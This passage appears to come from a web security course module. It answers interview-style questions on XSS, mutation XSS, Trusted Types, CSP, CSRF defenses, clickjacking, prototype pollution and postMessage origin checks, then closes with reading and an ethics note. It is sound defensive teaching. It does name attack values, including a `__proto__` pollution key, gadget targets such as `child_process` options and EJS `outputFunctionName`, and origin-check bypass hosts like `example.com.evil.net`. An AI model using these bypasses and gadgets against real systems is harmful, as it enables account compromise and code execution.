Don't build JS source by hand. Serialize with a JSON encoder, then escape the characters that matter to the *HTML* parser: replace `<`, `>`, `&`, U+2028 and U+2029 with `\uXXXX` escapes, so `</script>` and `<!--` can never appear. Or, better, put the JSON in `<script type="application/json" id="data">` (non-executable) and read it with `JSON.parse(document.getElementById('data').textContent)`. Framework helpers do this, e.g. Jinja2's `|tojson` and Django's `json_script`.
</details>

<details><summary>4. What is mutation XSS and how do sanitizers defend against it?</summary>

mXSS happens when sanitized HTML, once serialized and re-parsed (e.g. assigned to `innerHTML`), produces a *different* DOM than the one the sanitizer inspected. It exploits HTML parser quirks: namespace switching between HTML, SVG and MathML, `<noscript>`, foster-parenting in tables, and `<style>`/`<title>` raw-text handling. A tree that was inert becomes active. DOMPurify defends by parsing with the browser's own parser, checking namespace consistency, removing known-dangerous element/namespace combinations, and offering `RETURN_DOM`/`RETURN_TRUSTED_TYPE` to avoid a second serialization round-trip. Operationally: keep it updated, sanitize right before the sink, and never post-process the output.
</details>

<details><summary>5. What are Trusted Types and how do they change the economics of DOM XSS?</summary>

Trusted Types is a browser feature, enabled via `Content-Security-Policy: require-trusted-types-for 'script'`, that makes DOM XSS sinks (`innerHTML`, `eval`, `script.src`, and so on) reject plain strings and accept only typed objects (`TrustedHTML`, `TrustedScript`, `TrustedScriptURL`). Those objects can only be created by named policies registered with `trustedTypes.createPolicy`, which can be allowlisted in the CSP. Every injection path must then go through a small set of reviewed policy functions. You audit a handful of policies instead of thousands of sink call sites, and the browser blocks and reports any missed sink at runtime. Roll out in report-only mode first.
</details>

<details><summary>6. Does a strict CSP make output encoding unnecessary?</summary>

No. CSP is defense in depth. It doesn't stop HTML injection for phishing, dangling-markup data exfiltration, script gadgets in trusted libraries, DOM XSS through your own nonce'd code, or attacks in browsers or contexts where the policy isn't applied (e.g. a JSON endpoint rendered as HTML because `nosniff` is missing). Nonce leaks or reuse (cached pages) also defeat it. Encode correctly first, then use CSP to reduce the impact of the bugs you'll inevitably miss.
</details>

<details><summary>7. Explain CSRF and the conditions required for it.</summary>

CSRF makes the victim's browser send a state-changing request to a site where they're authenticated, using ambient credentials the browser attaches automatically (usually cookies). Conditions: (1) authentication is ambient (cookies, HTTP auth, client certs, IP allowlists); (2) the action's parameters are predictable (no unguessable token); (3) the request can be produced cross-site without a CORS preflight (form POST with urlencoded, multipart or text/plain body, or a GET). The attacker never needs to read the response, so SOP doesn't help.
</details>

<details><summary>8. Compare SameSite cookies, Origin checking, and CSRF tokens. Which would you deploy?</summary>

All three, layered. SameSite=Lax is cheap and blocks cross-site POSTs in modern browsers, but not same-site attackers (compromised subdomains) or state-changing GETs. Origin/Fetch-Metadata checks are stateless, forgery-proof headers that stop same-site attackers if you compare exact origins, but some clients omit them, so missing headers must be handled. Synchronizer or signed double-submit tokens work regardless of browser behaviour and stop all non-XSS attackers, at the cost of state and plumbing. Most frameworks give you tokens for free, so: SameSite=Lax + `__Host-` cookies + Origin check + framework token on all state-changing endpoints. None of these survives XSS.
</details>

<details><summary>9. Why is the unsigned double-submit cookie pattern weak?</summary>

Double-submit compares a cookie value with the same value in a header or body parameter. The server trusts that only same-origin JS could read the cookie and copy it. But an attacker who can *write* cookies for your domain (a sibling subdomain setting `Domain=example.com`, an http MITM before HSTS, or a cookie-injection bug) can plant a known cookie value and submit the matching parameter. Fix: sign the token and bind it to the session (HMAC(session_id)), or use the `__Host-` prefix so siblings can't set it.
</details>

<details><summary>10. How does clickjacking work and what is the correct fix?</summary>

The attacker loads your page in a transparent iframe positioned over decoy UI, so the victim's click (or drag, or keystrokes) lands on your real, authenticated controls. The correct fix is a response header: `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`/specific partners), with `X-Frame-Options: DENY` for legacy browsers. JS frame-busting can be defeated with sandboxed iframes, `onbeforeunload` tricks and double framing. SameSite cookies add depth, because the framed page renders logged-out in cross-site iframes.
</details>

<details><summary>11. Walk through server-side prototype pollution and how you'd find gadgets.</summary>

A source lets attacker-controlled keys reach an assignment like `obj[k1][k2] = v` with `k1 = "__proto__"` (recursive merge, `_.set`, query parsers), which writes onto `Object.prototype`. Every object then inherits the property. Impact depends on gadgets: code that reads an optional property from a plain object and does something sensitive with it. Examples: authorization flags, `child_process` options (`shell`, `env`, `NODE_OPTIONS`), template compiler options (EJS `outputFunctionName`), or HTTP client options. To find gadgets: grep for options objects passed to sensitive APIs, fuzz with a polluted prototype and diff behaviour, and consult published gadget lists. Fix sources (key filtering, `Object.create(null)`, `Map`) *and* gadgets (`Object.hasOwn`, explicit defaults).
</details>

<details><summary>12. What's wrong with `if (event.origin.indexOf("example.com") !== -1)`?</summary>

It's a substring match on a string the attacker partly controls. `https://example.com.evil.net`, `https://notexample.com` and `https://evil.net/?example.com`-style tricks (for URL-based checks) all pass. Compare the full origin with an exact allowlist (`new Set(["https://app.example.com"]).has(e.origin)`), additionally check `e.source` is the expected window, schema-validate `e.data`, and use safe sinks. On the sending side, always pass an explicit `targetOrigin`; never send secrets to `"*"`.
</details>

<details><summary>13. Why is an "only" open redirect sometimes a high-severity bug?</summary>

Because it's a chaining primitive. In OAuth, a lax `redirect_uri` check combined with an open redirect on the client domain can leak authorization codes or tokens to the attacker (implicit-flow tokens in the fragment survive redirects). In SSRF filters, an allowlisted host that redirects to internal addresses bypasses the filter if the fetcher follows redirects. It can bypass CSP host allowlists, turn cross-site into same-site navigations (SameSite bypass), and become DOM XSS if the redirect target can be `javascript:`. Severity depends on what it chains with.
</details>

<details><summary>14. A React app never uses dangerouslySetInnerHTML. Is it safe from XSS?</summary>

Mostly safer, not safe. JSX escapes text and attribute values, but: `href={userUrl}` still accepts `javascript:` URLs (React warns but, as of React 18, doesn't block them); server-side rendering with hydration data can be vulnerable if state is serialized into `<script>` unsafely; refs with direct DOM manipulation (`ref.current.innerHTML`), third-party components, Markdown renderers and `eval`-style code paths remain; and CSS-in-JS with user values can inject CSS. Add URL sanitization, safe SSR serialization, ESLint security rules, CSP and Trusted Types.
</details>

<details><summary>15. How would you protect a JSON API that uses cookie authentication against CSRF?</summary>

Require `Content-Type: application/json` and reject everything else, which forces a CORS preflight for cross-origin callers. Ensure CORS allows only exact trusted origins (Module 06). Verify `Origin`/`Sec-Fetch-Site` on state-changing methods. Set cookies with `SameSite=Lax` (or Strict) and `__Host-`. For defense in depth, add a custom header or token that the SPA sends (e.g. `X-CSRF-Token` read from a non-HttpOnly `__Host-` cookie and HMAC-bound to the session). Don't accept `text/plain` bodies as JSON, and don't allow state changes on GET.
</details>

<details><summary>16. What's the risk of loading a third-party analytics script, and how do you mitigate it?</summary>

A third-party script runs with your origin's full privileges. It can read the DOM (including PII and CSRF tokens), call your APIs as the user, and exfiltrate data. Compromise of the vendor or its domain (Magecart incidents, the 2024 polyfill.io takeover) hits every site that includes it. Mitigations: avoid it on sensitive pages, self-host pinned versions, use Subresource Integrity for static files, run widgets in sandboxed cross-origin iframes communicating via validated `postMessage`, enforce CSP (`strict-dynamic` trusts what your nonce'd loaders load, so keep the loader list tight), and inventory and monitor scripts (CSP reports, page-integrity monitoring).
</details>

## Further reading
- OWASP Cheat Sheets: Cross Site Scripting Prevention, DOM based XSS Prevention, Cross-Site Request Forgery Prevention, Clickjacking Defense, HTML5 Security (postMessage).
- WHATWG HTML Standard, §13.2 "Parsing HTML documents" (tokenizer states, tree construction).
- W3C Trusted Types spec; web.dev "Prevent DOM-based cross-site scripting vulnerabilities with Trusted Types".
- Cure53 DOMPurify (README and security notes); Michał Bentkowski, "Mutation XSS via namespace confusion" (2020).
- Lekies et al., "Code-Reuse Attacks for the Web: Breaking XSS Mitigations via Script Gadgets", CCS 2017.
- Kang, Song et al., research on client-side and server-side prototype pollution; Olivier Arteau, "Prototype pollution attack in NodeJS application" (NorthSec 2018); Gareth Heyes, "Server-side prototype pollution" (PortSwigger Research, 2023).
- RFC 6265bis (SameSite); W3C Fetch Metadata Request Headers; web.dev "Protect your resources from web attacks with Fetch Metadata".
- Rydstedt et al., "Busting Frame Busting", Stanford, 2010.
- PortSwigger Web Security Academy: XSS, CSRF, clickjacking, DOM-based vulnerabilities, prototype pollution.

## Ethics & legal note
XSS and CSRF payloads run in *other people's* browsers and act with their identities. Only test against these labs, your own deployments, or programs that authorize it. On real targets, use benign proofs (`alert(document.domain)`, or a callback to infrastructure you control with no data captured), never exfiltrate real users' data, and be extremely careful with **stored** payloads: they fire for every visitor until removed, so clean up immediately and coordinate with the owner. Blind-XSS tooling that phones home from internal admin panels must be in scope explicitly. Unauthorized testing is illegal under laws such as the CFAA and the Computer Misuse Act.
